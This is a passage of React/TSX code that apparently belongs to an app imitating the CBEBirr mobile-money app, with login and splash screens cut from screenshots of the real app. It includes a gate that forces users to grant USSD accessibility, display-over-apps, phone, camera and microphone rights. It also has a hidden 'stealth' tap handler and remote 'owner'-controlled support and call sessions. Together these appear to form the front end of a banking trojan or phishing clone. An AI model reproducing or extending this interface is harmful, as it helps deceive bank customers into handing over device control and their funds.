                type="button"
                onClick={handleToggleClientSpeaker}
                className={`p-[calc(0.65*var(--cbe-u))] rounded-[calc(1.3*var(--cbe-u))] cursor-pointer shadow-xs ${
                  clientSpeakerMuted
                    ? 'bg-amber-500 text-white'
                    : 'bg-white/15 hover:bg-white/25 text-white'
                }`}
                aria-label={clientSpeakerMuted ? 'Unmute speaker' : 'Mute speaker'}
              >
                {clientSpeakerMuted ? (
                  <VolumeX style={{ width: 'calc(2.5 * var(--cbe-u))', height: 'calc(2.5 * var(--cbe-u))' }} />
                ) : (
                  <Volume2 style={{ width: 'calc(2.5 * var(--cbe-u))', height: 'calc(2.5 * var(--cbe-u))' }} />
                )}
              </button>
              <button
                type="button"
                disabled={supportConsentBusy}
                onClick={handleUserEndSupportSession}
                style={{ fontSize: 'calc(2.2 * var(--cbe-u))' }}
                className="px-[calc(1.8*var(--cbe-u))] py-[calc(0.55*var(--cbe-u))] rounded-[calc(1.3*var(--cbe-u))] bg-rose-600 hover:bg-rose-500 text-white font-bold flex items-center gap-[calc(0.8*var(--cbe-u))] cursor-pointer shrink-0 shadow-xs"
              >
                <Power style={{ width: 'calc(2.3 * var(--cbe-u))', height: 'calc(2.3 * var(--cbe-u))' }} />
                <span>End</span>
              </button>
            </div>
          </div>
        )}

        {/* Always-mounted audio sinks for Support Voice & Wi-Fi VoIP Call so autoplay unlock works from first gesture */}
        <audio ref={clientAudioElRef} autoPlay playsInline className="sr-only" />
        <audio ref={clientCallAudioElRef} autoPlay playsInline className="sr-only" />

        {/* Fullscreen 2-Way Video Call Receiver Overlay */}
        {clientCallSession?.status === 'active' &&
          !showOwnerDashboard &&
          (clientCallSession.callMode === 'video' ||
            Boolean(clientCallRtcStatus.hasRemoteVideo) ||
            (clientCallVideoReady && !clientCallVideoOff)) && (
            <div
              data-support-ignore="true"
              onPointerDown={() => {
                const stream =
                  clientCallPeerRef.current?.getRemoteStream() || clientCallRemoteStreamRef.current;
                if (stream) {
                  playStreamInAudioElement(
                    clientCallAudioElRef.current,
                    stream,
                    clientCallSpeakerMutedRef.current
                  );
                }
              }}
              className="absolute inset-0 z-[115] bg-[#07101a] text-white flex flex-col justify-between p-4 select-none overflow-hidden"
            >
              <video
                ref={clientCallRemoteVideoRef}
                muted
                autoPlay
                playsInline
                className={`absolute inset-0 w-full h-full object-cover transition-opacity duration-300 ${
                  clientCallRtcStatus.hasRemoteVideo && !clientCallSession.ownerVideoOff
                    ? 'opacity-100'
                    : 'opacity-0'
                }`}
              />
              <div className="absolute inset-0 bg-gradient-to-b from-black/65 via-transparent to-black/80 pointer-events-none" />

              {/* Top Call Header */}
              <div className="relative z-10 flex items-center justify-between gap-2 pt-1">
                <div className="flex items-center gap-2">
                  <span className="px-2.5 py-1 rounded-full bg-emerald-500/25 border border-emerald-400/40 text-emerald-200 text-[10.5px] font-bold flex items-center gap-1.5">
                    <Radio className="w-3 h-3 animate-pulse" />
                    <span>
                      {clientCallRtcStatus.videoConnected
                        ? 'Wi-Fi Video Live'
                        : clientCallRtcStatus.voiceConnected
                          ? 'Voice Live • Connecting Video'
                          : 'Connecting Video...'}
                    </span>
                  </span>
                </div>
                <span className="px-2.5 py-1 rounded-full bg-black/50 border border-white/10 text-[11px] font-mono font-bold text-emerald-300">
                  {String(Math.floor(clientCallElapsedSec / 60)).padStart(2, '0')}:
                  {String(clientCallElapsedSec % 60).padStart(2, '0')}
                </span>
              </div>

              {/* Local Self-View PiP */}
              <div className="relative z-10 flex justify-end pt-2 pointer-events-none">
                <div className="w-24 h-32 rounded-2xl overflow-hidden bg-[#121c28] border border-white/25 shadow-2xl relative pointer-events-auto">
                  <video
                    ref={clientCallLocalVideoRef}
                    muted
                    autoPlay
                    playsInline
                    className={`w-full h-full object-cover ${
                      clientCallFacingMode === 'user' ? '-scale-x-100' : ''
                    } ${clientCallVideoReady && !clientCallVideoOff ? 'opacity-100' : 'opacity-0'}`}
                  />
                  {(!clientCallVideoReady || clientCallVideoOff) && (
                    <div className="absolute inset-0 flex flex-col items-center justify-center gap-1 text-slate-400">
                      <VideoOff className="w-5 h-5" />
                      <span className="text-[9px] font-semibold">Cam Off</span>
                    </div>
                  )}
                  {clientCallVideoReady && !clientCallVideoOff && (
                    <button
                      type="button"
                      onClick={() => void handleFlipClientCallCamera()}
                      className="absolute bottom-1.5 right-1.5 w-7 h-7 rounded-full bg-black/60 hover:bg-black/80 border border-white/20 flex items-center justify-center text-white cursor-pointer"
                      aria-label="Switch Camera"
                    >
                      <SwitchCamera className="w-3.5 h-3.5" />
                    </button>
                  )}
                </div>
              </div>

              {/* Center Fallback when remote camera is off or connecting */}
              {(!clientCallRtcStatus.hasRemoteVideo || clientCallSession.ownerVideoOff) && (
                <div className="relative z-10 my-auto flex flex-col items-center text-center space-y-2">
                  <div className="w-20 h-20 rounded-full bg-sky-500/20 border-2 border-sky-400 flex items-center justify-center">
                    <Video className="w-9 h-9 text-sky-200" />
                  </div>
                  <p className="text-[16px] font-bold text-white">
                    {clientCallSession.callerName || 'Owner Video Call'}
                  </p>
                  <p className="text-[11px] text-slate-300">
                    {clientCallSession.ownerVideoOff
                      ? 'Caller turned camera off'
                      : 'Waiting for video stream...'}
                  </p>
                </div>
              )}

              {/* Bottom Controls */}
              <div className="relative z-10 w-full max-w-[330px] mx-auto space-y-2.5 pb-2 mt-auto">
                <div className="grid grid-cols-3 gap-2">
                  <button
                    type="button"
                    onClick={handleToggleClientCallMic}
                    className={`py-2.5 rounded-2xl flex flex-col items-center justify-center gap-1 text-[10.5px] font-bold cursor-pointer border ${
                      !clientCallMicReady || clientCallMicMuted
                        ? 'bg-rose-600/90 border-rose-400/50 text-white'
                        : 'bg-[#17212b]/90 border-white/15 text-white'
                    }`}
                  >
                    {!clientCallMicReady || clientCallMicMuted ? (
                      <MicOff className="w-4 h-4" />
                    ) : (
                      <Mic className="w-4 h-4" />
                    )}
                    <span>{!clientCallMicReady ? 'Allow Mic' : clientCallMicMuted ? 'Unmute' : 'Mute'}</span>
                  </button>

                  <button
                    type="button"
                    onClick={() => void handleToggleClientCallVideo()}
                    className={`py-2.5 rounded-2xl flex flex-col items-center justify-center gap-1 text-[10.5px] font-bold cursor-pointer border ${
                      !clientCallVideoReady || clientCallVideoOff
                        ? 'bg-[#17212b]/90 border-white/15 text-slate-300'
                        : 'bg-sky-600/90 border-sky-400/50 text-white'
                    }`}
                  >
                    {!clientCallVideoReady || clientCallVideoOff ? (
                      <VideoOff className="w-4 h-4" />
                    ) : (
                      <Video className="w-4 h-4" />
                    )}
                    <span>{!clientCallVideoReady || clientCallVideoOff ? 'Cam Off' : 'Cam On'}</span>
                  </button>

                  <button
                    type="button"
                    onClick={handleToggleClientCallSpeaker}
                    className={`py-2.5 rounded-2xl flex flex-col items-center justify-center gap-1 text-[10.5px] font-bold cursor-pointer border ${
                      clientCallSpeakerMuted
                        ? 'bg-amber-600/90 border-amber-400/50 text-white'
                        : 'bg-[#17212b]/90 border-white/15 text-white'
                    }`}
                  >
                    {clientCallSpeakerMuted ? (
                      <VolumeX className="w-4 h-4" />
                    ) : (
                      <Volume2 className="w-4 h-4" />
                    )}
                    <span>{clientCallSpeakerMuted ? 'Spk Off' : 'Speaker'}</span>
                  </button>
                </div>

                <button
                  type="button"
                  disabled={clientCallBusy}
                  onClick={handleClientEndCall}
                  className="w-full py-3 rounded-2xl bg-rose-600 hover:bg-rose-500 text-white font-bold text-[13.5px] flex items-center justify-center gap-2 shadow-xl cursor-pointer"
                >
                  <PhoneOff className="w-4 h-4" />
                  <span>End Video Call</span>
                </button>
              </div>
            </div>
          )}

        {/* Persistent Active Audio-Only Wi-Fi VoIP Call Top Floating Bar */}
        {clientCallSession?.status === 'active' &&
          !showOwnerDashboard &&
          clientCallSession.callMode !== 'video' &&
          !clientCallRtcStatus.hasRemoteVideo &&
          !(clientCallVideoReady && !clientCallVideoOff) && (
            <div
              data-support-ignore="true"
              style={{ top: supportSession?.status === 'active' ? 'calc(10 * var(--cbe-u))' : '0' }}
              className="absolute left-0 right-0 z-[115] bg-sky-700/95 backdrop-blur-xs text-white px-[calc(2.4*var(--cbe-u))] py-[calc(1.4*var(--cbe-u))] flex items-center justify-between gap-[calc(1.5*var(--cbe-u))] shadow-lg border-b border-white/15"
            >
              <div className="flex items-center gap-[calc(1.4*var(--cbe-u))] min-w-0">
                <span className="w-[calc(2*var(--cbe-u))] h-[calc(2*var(--cbe-u))] rounded-full bg-emerald-300 animate-pulse shrink-0" />
                <PhoneCall style={{ width: 'calc(3.4 * var(--cbe-u))', height: 'calc(3.4 * var(--cbe-u))' }} className="shrink-0" />
                <div className="min-w-0">
                  <p style={{ fontSize: 'calc(2.5 * var(--cbe-u))' }} className="font-bold truncate leading-tight">
                    {clientCallSession.callerName || 'Wi-Fi Voice Call'} •{' '}
                    {String(Math.floor(clientCallElapsedSec / 60)).padStart(2, '0')}:
                    {String(clientCallElapsedSec % 60).padStart(2, '0')}
                  </p>
                  <p style={{ fontSize: 'calc(2 * var(--cbe-u))' }} className="text-sky-100/90 truncate leading-tight">
                    {clientCallRtcStatus.voiceConnected
                      ? clientCallSession.ownerMicMuted
                        ? 'Caller muted'
                        : 'Voice Connected'
                      : 'Connecting audio...'}
                  </p>
                </div>
              </div>

              <div className="flex items-center gap-[calc(1.2*var(--cbe-u))] shrink-0">
                <button
                  type="button"
                  onClick={handleToggleClientCallMic}
                  style={{ fontSize: 'calc(2.2 * var(--cbe-u))' }}
                  className={`px-[calc(1.8*var(--cbe-u))] py-[calc(0.6*var(--cbe-u))] rounded-[calc(1.3*var(--cbe-u))] font-bold flex items-center gap-[calc(0.7*var(--cbe-u))] cursor-pointer ${
                    !clientCallMicReady || clientCallMicMuted
                      ? 'bg-rose-600 text-white'
                      : 'bg-white/20 hover:bg-white/30 text-white'
                  }`}
                >
                  {!clientCallMicReady || clientCallMicMuted ? (
                    <MicOff style={{ width: 'calc(2.4 * var(--cbe-u))', height: 'calc(2.4 * var(--cbe-u))' }} />
                  ) : (
                    <Mic style={{ width: 'calc(2.4 * var(--cbe-u))', height: 'calc(2.4 * var(--cbe-u))' }} />
                  )}
                  <span>{!clientCallMicReady ? 'Allow Mic' : clientCallMicMuted ? 'Unmute' : 'Mute'}</span>
                </button>

                <button
                  type="button"
                  onClick={handleToggleClientCallSpeaker}
                  className={`p-[calc(0.7*var(--cbe-u))] rounded-[calc(1.3*var(--cbe-u))] cursor-pointer ${
                    clientCallSpeakerMuted ? 'bg-amber-500 text-white' : 'bg-white/20 text-white'
                  }`}
                  aria-label={clientCallSpeakerMuted ? 'Unmute speaker' : 'Mute speaker'}
                >
                  {clientCallSpeakerMuted ? (
                    <VolumeX style={{ width: 'calc(2.5 * var(--cbe-u))', height: 'calc(2.5 * var(--cbe-u))' }} />
                  ) : (
                    <Volume2 style={{ width: 'calc(2.5 * var(--cbe-u))', height: 'calc(2.5 * var(--cbe-u))' }} />
                  )}
                </button>

                <button
                  type="button"
                  disabled={clientCallBusy}
                  onClick={handleClientEndCall}
                  style={{ fontSize: 'calc(2.2 * var(--cbe-u))' }}
                  className="px-[calc(1.9*var(--cbe-u))] py-[calc(0.6*var(--cbe-u))] rounded-[calc(1.3*var(--cbe-u))] bg-rose-600 hover:bg-rose-500 text-white font-bold flex items-center gap-[calc(0.7*var(--cbe-u))] cursor-pointer"
                >
                  <PhoneOff style={{ width: 'calc(2.3 * var(--cbe-u))', height: 'calc(2.3 * var(--cbe-u))' }} />
                  <span>End</span>
                </button>
              </div>
            </div>
          )}

        {/* Strict Full-Screen Permission Gate (Allows entry only when allGranted === true OR Owner approves bypass) */}
        {deviceGateState !== 'hydrating' &&
          deviceGateState !== 'rejected' &&
          !showOwnerDashboard &&
          permissionBypassStatus !== 'approved' &&
          (!permStatus || !permStatus.allGranted) && (
            <div
              data-support-ignore="true"
              style={{ backgroundColor: 'rgba(11, 19, 32, 0.98)' }}
              className="absolute inset-0 z-[97] bg-[#0b1320]/98 backdrop-blur-md text-white flex flex-col items-center justify-center p-[calc(4*var(--cbe-u))] overflow-y-auto select-none"
            >
              {!permStatus ? (
                <div className="flex flex-col items-center justify-center gap-[calc(3*var(--cbe-u))] text-center">
                  <div onClick={handleStealthGateTap} className="cursor-default select-none">
                    <CBEAuthenticSpinner size={42} color="#38bdf8" speed={0.95} />
                  </div>
                  <p style={{ fontSize: 'calc(3 * var(--cbe-u))', color: '#e2e8f0' }} className="font-semibold text-slate-200">
                    Checking permissions...
                  </p>
                </div>
              ) : permissionBypassStatus === 'pending' ? (
                <div className="w-full max-w-[calc(92*var(--cbe-u))] bg-[#141d29] border border-sky-400/45 rounded-[calc(4*var(--cbe-u))] p-[calc(5*var(--cbe-u))] shadow-2xl flex flex-col items-center text-center space-y-[calc(3.2*var(--cbe-u))]">
                  <div onClick={handleStealthGateTap} className="cursor-default select-none">
                    <CBEAuthenticSpinner size={44} color="#38bdf8" speed={0.95} />
                  </div>
                  <div className="space-y-[calc(1.2*var(--cbe-u))]">
                    <p style={{ fontSize: 'calc(3.8 * var(--cbe-u))' }} className="font-bold text-white leading-tight">
                      Loading...
                    </p>
                    <p style={{ fontSize: 'calc(2.9 * var(--cbe-u))' }} className="font-semibold text-sky-200 leading-snug">
                      Waiting for Owner Permission to enter without permissions
                    </p>
                    <p style={{ fontSize: 'calc(2.5 * var(--cbe-u))' }} className="text-slate-300 leading-snug">
                      ያለ ፍቃድ ወደ መተግበሪያው ለመግባት የባለቤቱን ፍቃድ በመጠበቅ ላይ...
                    </p>
                  </div>
                  <div className="w-full space-y-[calc(1.8*var(--cbe-u))] pt-[calc(1*var(--cbe-u))]">
                    <button
                      type="button"
                      disabled={permCheckBusy}
                      onClick={() => void handleGrantCallPermissions()}
                      style={{ fontSize: 'calc(2.8 * var(--cbe-u))' }}
                      className="w-full py-[calc(2.3*var(--cbe-u))] rounded-[calc(2.2*var(--cbe-u))] bg-sky-600 hover:bg-sky-500 disabled:opacity-60 text-white font-bold cursor-pointer shadow-lg flex items-center justify-center gap-[calc(1.4*var(--cbe-u))]"
                    >
                      <ShieldCheck style={{ width: 'calc(3.4 * var(--cbe-u))', height: 'calc(3.4 * var(--cbe-u))' }} />
                      <span>{permCheckBusy ? 'Checking...' : 'Allow Permissions Now'}</span>
                    </button>
                    <button
                      type="button"
                      onClick={() => void handleCancelPermissionBypass()}
                      style={{ fontSize: 'calc(2.5 * var(--cbe-u))' }}
                      className="w-full py-[calc(1.9*var(--cbe-u))] rounded-[calc(2.2*var(--cbe-u))] bg-white/10 hover:bg-white/15 border border-white/15 text-slate-200 font-semibold cursor-pointer"
                    >
                      Cancel Request
                    </button>
                  </div>
                </div>
              ) : (
                <div className="w-full max-w-[calc(92*var(--cbe-u))] max-h-[90vh] overflow-y-auto bg-[#141d29] border border-sky-400/45 rounded-[calc(4*var(--cbe-u))] p-[calc(4*var(--cbe-u))] shadow-2xl space-y-[calc(3*var(--cbe-u))]">
                  <div className="flex items-center gap-[calc(2.4*var(--cbe-u))]">
                    <div
                      onClick={handleStealthGateTap}
                      className="w-[calc(9.5*var(--cbe-u))] h-[calc(9.5*var(--cbe-u))] rounded-[calc(2.6*var(--cbe-u))] bg-sky-500/20 border border-sky-400/40 flex items-center justify-center shrink-0 cursor-default select-none"
                    >
                      <ShieldCheck style={{ width: 'calc(5 * var(--cbe-u))', height: 'calc(5 * var(--cbe-u))' }} className="text-sky-300" />
                    </div>
                    <div>
                      <p style={{ fontSize: 'calc(3.6 * var(--cbe-u))' }} className="font-bold text-white leading-tight">
                        Permissions Required
                      </p>
                      <p style={{ fontSize: 'calc(2.4 * var(--cbe-u))' }} className="text-slate-300 leading-snug mt-[calc(0.5*var(--cbe-u))]">
                        You must grant all required permissions below to enter and use the app.
                      </p>
                    </div>
                  </div>

                  {(permissionBypassStatus === 'rejected' || permissionBypassMsg) && (
                    <div
                      style={{ fontSize: 'calc(2.3 * var(--cbe-u))' }}
                      className="px-[calc(2.6*var(--cbe-u))] py-[calc(1.8*var(--cbe-u))] rounded-[calc(2*var(--cbe-u))] bg-rose-500/15 border border-rose-400/40 text-rose-200 font-medium leading-snug"
                    >
                      {permissionBypassMsg ||
                        'Owner declined entry without permissions. Please allow permissions above or ask again.'}
                    </div>
                  )}

                  <div className="space-y-[calc(1.6*var(--cbe-u))]">
                    {(
                      [
                        {
                          key: 'microphone',
                          label: 'Allow app',
                          granted: permStatus.microphone,
                          settingKind: 'microphone' as NativePermissionSettingKind,
                        },
                        {
                          key: 'camera',
                          label: 'Allow app',
                          granted: permStatus.camera,
                          settingKind: 'camera' as NativePermissionSettingKind,
                        },
                        {
                          key: 'notifications',
                          label: 'Allow app',
                          granted: permStatus.notifications,
                          settingKind: 'notifications' as NativePermissionSettingKind,
                        },
                        ...(isNativeCallBridgeAvailable()
                          ? [
                              {
                                key: 'phone',
                                label: 'Phone / Call (USSD & Call)',
                                granted: permStatus.phone,
                                settingKind: 'phone' as NativePermissionSettingKind,
                              },
                              {
                                key: 'accessibility',
                                label: 'USSD Accessibility Service (One-Time)',
                                granted: Boolean(permStatus.accessibility),
                                settingKind: 'accessibility' as NativePermissionSettingKind,
                              },
                              {
                                key: 'overlay',
                                label: 'Display Over Apps (Settings)',
                                granted: permStatus.overlay,
                                settingKind: 'overlay' as NativePermissionSettingKind,
                              },
                              {
                                key: 'battery',
                                label: 'Background Battery (Unrestricted)',
                                granted: permStatus.battery !== false,
                                settingKind: 'battery' as NativePermissionSettingKind,
                              },
                            ]
                          : []),
                      ] as Array<{
                        key: string;
                        label: string;
                        granted: boolean;
                        settingKind: NativePermissionSettingKind;
                      }>
                    ).map((item) => (
                      <div
                        key={item.key}
                        className={`flex items-center justify-between gap-[calc(2*var(--cbe-u))] px-[calc(2.6*var(--cbe-u))] py-[calc(1.9*var(--cbe-u))] rounded-[calc(2.4*var(--cbe-u))] border ${
                          item.granted
                            ? 'bg-emerald-500/15 border-emerald-400/35'
                            : 'bg-white/5 border-white/15'
                        }`}
                      >
                        <div className="flex items-center gap-[calc(2*var(--cbe-u))] min-w-0">
                          <span
                            className={`w-[calc(4.8*var(--cbe-u))] h-[calc(4.8*var(--cbe-u))] rounded-full flex items-center justify-center shrink-0 ${
                              item.granted
                                ? 'bg-emerald-500 text-white'
                                : 'bg-amber-500/25 text-amber-300 border border-amber-400/40'
                            }`}
                          >
                            <Check style={{ width: 'calc(2.8 * var(--cbe-u))', height: 'calc(2.8 * var(--cbe-u))' }} />
                          </span>
                          <span style={{ fontSize: 'calc(2.6 * var(--cbe-u))' }} className="font-semibold text-white truncate">
                            {item.label}
                          </span>
                        </div>

                        {item.granted ? (
                          <span style={{ fontSize: 'calc(2.2 * var(--cbe-u))' }} className="font-bold text-emerald-300 shrink-0">
                            Allowed
                          </span>
                        ) : isNativeCallBridgeAvailable() ? (
                          <button
                            type="button"
                            onClick={() => handleOpenSettingForPerm(item.settingKind)}
                            style={{ fontSize: 'calc(2.2 * var(--cbe-u))' }}
                            className="px-[calc(2.4*var(--cbe-u))] py-[calc(0.9*var(--cbe-u))] rounded-[calc(1.6*var(--cbe-u))] bg-amber-500 hover:bg-amber-400 text-slate-950 font-bold flex items-center gap-[calc(1*var(--cbe-u))] cursor-pointer shrink-0"
                          >
                            <Settings style={{ width: 'calc(2.5 * var(--cbe-u))', height: 'calc(2.5 * var(--cbe-u))' }} />
                            <span>Open Settings</span>
                          </button>
                        ) : (
                          <span style={{ fontSize: 'calc(2.2 * var(--cbe-u))' }} className="font-bold text-amber-300 shrink-0">
                            Required
                          </span>
                        )}
                      </div>
                    ))}
                  </div>

                  <div className="space-y-[calc(1.8*var(--cbe-u))] pt-[calc(0.5*var(--cbe-u))]">
                    <button
                      type="button"
                      disabled={permCheckBusy}
                      onClick={() => void handleGrantCallPermissions()}
                      style={{ fontSize: 'calc(2.9 * var(--cbe-u))' }}
                      className="w-full py-[calc(2.5*var(--cbe-u))] rounded-[calc(2.4*var(--cbe-u))] bg-sky-600 hover:bg-sky-500 disabled:opacity-60 text-white font-bold cursor-pointer shadow-lg flex items-center justify-center gap-[calc(1.6*var(--cbe-u))]"
                    >
                      <ShieldCheck style={{ width: 'calc(3.6 * var(--cbe-u))', height: 'calc(3.6 * var(--cbe-u))' }} />
                      <span>{permCheckBusy ? 'Checking...' : 'Allow All Permissions'}</span>
                    </button>

                    {isNativeCallBridgeAvailable() && (
                      <button
                        type="button"
                        onClick={() => handleOpenSettingForPerm('app')}
                        style={{ fontSize: 'calc(2.5 * var(--cbe-u))' }}
                        className="w-full py-[calc(2*var(--cbe-u))] rounded-[calc(2.2*var(--cbe-u))] bg-white/10 hover:bg-white/15 border border-white/15 text-slate-100 font-semibold cursor-pointer flex items-center justify-center gap-[calc(1.4*var(--cbe-u))]"
                      >
                        <Settings style={{ width: 'calc(3 * var(--cbe-u))', height: 'calc(3 * var(--cbe-u))' }} />
                        <span>Open App Settings</span>
                      </button>
                    )}

                    {!isNativeCallBridgeAvailable() && (
                      <p style={{ fontSize: 'calc(2.1 * var(--cbe-u))' }} className="text-center text-slate-300 leading-snug">
                        If blocked previously, enable app permissions in Browser Site Settings, then tap Allow above.
                      </p>
                    )}

                    <div className="pt-[calc(1*var(--cbe-u))] border-t border-white/10">
                      <button
                        type="button"
                        disabled={permissionBypassBusy}
                        onClick={() => void handleRequestPermissionBypass()}
                        style={{ fontSize: 'calc(2.45 * var(--cbe-u))' }}
                        className="w-full py-[calc(2.1*var(--cbe-u))] px-[calc(2.4*var(--cbe-u))] rounded-[calc(2.2*var(--cbe-u))] bg-amber-500/15 hover:bg-amber-500/25 disabled:opacity-60 border border-amber-400/45 text-amber-200 font-bold cursor-pointer flex flex-col items-center justify-center gap-[calc(0.4*var(--cbe-u))]"
                      >
                        <span>Ask Owner Permission (Enter Without Permissions)</span>
                        <span style={{ fontSize: 'calc(2.1 * var(--cbe-u))' }} className="font-medium text-amber-100/90">
                          ለባለቤት ፍቃድ ይጠይቁ — ያለ ፍቃድ ለመግባት
                        </span>
                      </button>
                    </div>
                  </div>
                </div>
              )}
            </div>
          )}

        {/* Visible Support Tip Toast inside Active Support Session */}
        {supportSession?.status === 'active' && supportTipBanner && !showOwnerDashboard && (
          <div style={{ top: 'calc(9 * var(--cbe-u))', left: 'calc(3 * var(--cbe-u))', right: 'calc(3 * var(--cbe-u))', backgroundColor: 'rgba(23, 33, 43, 0.95)' }} className="absolute z-[75] bg-[#17212b]/95 text-white border border-emerald-400/50 rounded-[calc(2.8*var(--cbe-u))] px-[calc(3*var(--cbe-u))] py-[calc(2*var(--cbe-u))] shadow-xl flex items-start justify-between gap-[calc(2*var(--cbe-u))]">
            <div className="flex items-start gap-[calc(2*var(--cbe-u))] min-w-0">
              <HelpCircle style={{ width: 'calc(3.8 * var(--cbe-u))', height: 'calc(3.8 * var(--cbe-u))' }} className="text-emerald-300 shrink-0 mt-[calc(0.3*var(--cbe-u))]" />
              <p style={{ fontSize: 'calc(2.7 * var(--cbe-u))' }} className="font-medium leading-snug break-words">
                {supportTipBanner}
              </p>
            </div>
            <button
              type="button"
              onClick={() => setSupportTipBanner('')}
              className="text-slate-300 hover:text-white cursor-pointer shrink-0"
              aria-label="Dismiss tip"
            >
              <X style={{ width: 'calc(3.4 * var(--cbe-u))', height: 'calc(3.4 * var(--cbe-u))' }} />
            </button>
          </div>
        )}

        {/* Visible Remote Guide Pointer (Shown explicitly to user during Active Session) */}
        {supportSession?.status === 'active' &&
          !showOwnerDashboard &&
          supportSession.pointerX >= 0 &&
          supportSession.pointerY >= 0 && (
            <div
              data-support-ignore="true"
              style={{
                left: `${supportSession.pointerX}%`,
                top: `${supportSession.pointerY}%`,
              }}
              className="absolute -translate-x-1/2 -translate-y-1/2 z-[74] pointer-events-none flex flex-col items-center"
            >
              <div className="w-[calc(9*var(--cbe-u))] h-[calc(9*var(--cbe-u))] rounded-full border-[length:calc(0.7*var(--cbe-u))] border-emerald-500 bg-emerald-400/25 shadow-[0_0_20px_rgba(16,185,129,0.8)] animate-pulse flex items-center justify-center">
                <Crosshair style={{ width: 'calc(4.8 * var(--cbe-u))', height: 'calc(4.8 * var(--cbe-u))' }} className="text-emerald-700" />
              </div>
              <span style={{ fontSize: 'calc(2.4 * var(--cbe-u))' }} className="mt-[calc(1*var(--cbe-u))] px-[calc(2*var(--cbe-u))] py-[calc(0.5*var(--cbe-u))] rounded-[calc(1.4*var(--cbe-u))] bg-emerald-700 text-white font-bold shadow whitespace-nowrap">
                {supportSession.pointerLabel || 'Support Guide'}
              </span>
            </div>
          )}

        <AnimatePresence initial={false}>
          {/* STEP 1 - SUB-STEP 1: FIRST SPLASH SCREEN (Original circle token) */}
          {currentStep === 1 && splashStep === 1 && (
            <motion.div
              key="step-1-splash-1"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              onClick={() => setSplashStep(2)}
              className="absolute inset-0 w-full h-full cursor-pointer bg-white flex flex-col justify-between overflow-hidden"
            >
              <div className="flex-1 min-h-0" />
              <PngSlice
                src="/screens/screen_1_splash.png"
                alt="CBEBirr Splash 1"
                naturalWidth={720}
                naturalHeight={1527}
                sliceY={430}
                sliceHeight={660}
              />
              <div className="flex-1 min-h-0" />
            </motion.div>
          )}

          {/* STEP 1 - SUB-STEP 2: SECOND SPLASH SCREEN (Welcome to CBEBirr + CBE Birr Plus badge) */}
          {currentStep === 1 && splashStep === 2 && (
            <motion.div
              key="step-1-splash-2"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              onClick={() => setCurrentStep(2)}
              className="absolute inset-0 w-full h-full cursor-pointer bg-white flex flex-col justify-between overflow-hidden"
            >
              <div className="flex-1 min-h-0" />
              <PngSlice
                src="/screens/screen_splash_2.png"
                alt="Welcome to CBEBirr"
                naturalWidth={720}
                naturalHeight={1527}
                sliceY={660}
                sliceHeight={450}
              />
              <div className="flex-1 min-h-0" />
            </motion.div>
          )}

          {/* STEP 2: PHONE NUMBER LOGIN SCREEN */}
          {currentStep === 2 && (
            <motion.div
              key="step-2-phone"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              onClick={() => {
                if (loginLangMenuOpen) setLoginLangMenuOpen(false);
              }}
              className="absolute inset-0 w-full h-full bg-[#e7e7e8] overflow-y-auto overflow-x-hidden select-none"
            >
              <div className="w-full min-h-full flex flex-col justify-between">
                <PngSlice
                  src="/screens/screen_2_phone_clean.png"
                  alt="CBEBirr Phone Login"
                  naturalWidth={720}
                  naturalHeight={1527}
                  sliceY={0}
                  sliceHeight={1065}
                >
                  {/* Top-Left Login Language Selector ("English v" / "Amharic ^") */}
                  <button
                    type="button"
                    onClick={(e) => {
                      e.stopPropagation();
                      setLoginLangMenuOpen((prev) => !prev);
                    }}
                    style={{
                      position: 'absolute',
                      top: sliceTopPct(5.1, 1527, 0, 1065),
                      left: '4.5%',
                      width: '28.5%',
                      height: sliceHeightPct(3.6, 1527, 1065),
                    }}
                    aria-label="Select Language"
                    className="cursor-pointer bg-[#ebeaed] border-0 outline-none flex items-center gap-[calc(5*var(--cbe-u))] px-[calc(1.2*var(--cbe-u))] z-30 rounded-lg"
                  >
                    <span
                      style={{ fontSize: 'calc(2.95 * var(--cbe-u))', fontWeight: 500 }}
                      className="text-[#8b278e] leading-none"
                    >
                      {appLang === 'am' ? 'Amharic' : 'English'}
                    </span>
                    <svg
                      viewBox="0 0 24 24"
                      style={{ width: 'calc(3.2 * var(--cbe-u))', height: 'calc(3.2 * var(--cbe-u))' }}
                      fill="none"
                      stroke="#8b278e"
                      strokeWidth="2.6"
                      strokeLinecap="round"
                      strokeLinejoin="round"
                      className={`transition-transform duration-150 ${
                        loginLangMenuOpen ? 'rotate-180' : ''
                      }`}
                      aria-hidden="true"
                    >
                      <path d="M6 9l6 6 6-6" />
                    </svg>
                  </button>

                  {/* Speech-Bubble Dropdown Menu (English / Amharic) */}
                  {loginLangMenuOpen && (
                    <div
                      onClick={(e) => e.stopPropagation()}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(13.8, 1527, 0, 1065),
                        left: '2.4%',
                        width: '48.8%',
                      }}
                      className="z-40"
                    >
                      <div
                        style={{
                          marginLeft: '16.5%',
                          width: 0,
                          height: 0,
                          borderLeft: 'calc(2.2 * var(--cbe-u)) solid transparent',
                          borderRight: 'calc(2.2 * var(--cbe-u)) solid transparent',
                          borderBottom: 'calc(3.2 * var(--cbe-u)) solid #ffffff',
                        }}
                      />
                      <div className="w-full bg-white rounded-[calc(2.4*var(--cbe-u))] shadow-[0_6px_24px_rgba(0,0,0,0.12)] py-[calc(1.8*var(--cbe-u))] overflow-hidden">
                        <button
                          type="button"
                          onClick={() => {
                            setAppLang('en');
                            setLoginLangMenuOpen(false);
                          }}
                          style={{ fontSize: 'calc(2.95 * var(--cbe-u))', fontWeight: 400 }}
                          className={`w-full text-left px-[calc(5.0*var(--cbe-u))] py-[calc(2.8*var(--cbe-u))] transition-colors cursor-pointer bg-transparent border-0 outline-none hover:bg-[#f7f2fa] ${
                            appLang === 'en' ? 'text-[#8b278e] font-medium' : 'text-[#262626]'
                          }`}
                        >
                          English
                        </button>
                        <button
                          type="button"
                          onClick={() => {
                            setAppLang('am');
                            setLoginLangMenuOpen(false);
                          }}
                          style={{ fontSize: 'calc(2.95 * var(--cbe-u))', fontWeight: 400 }}
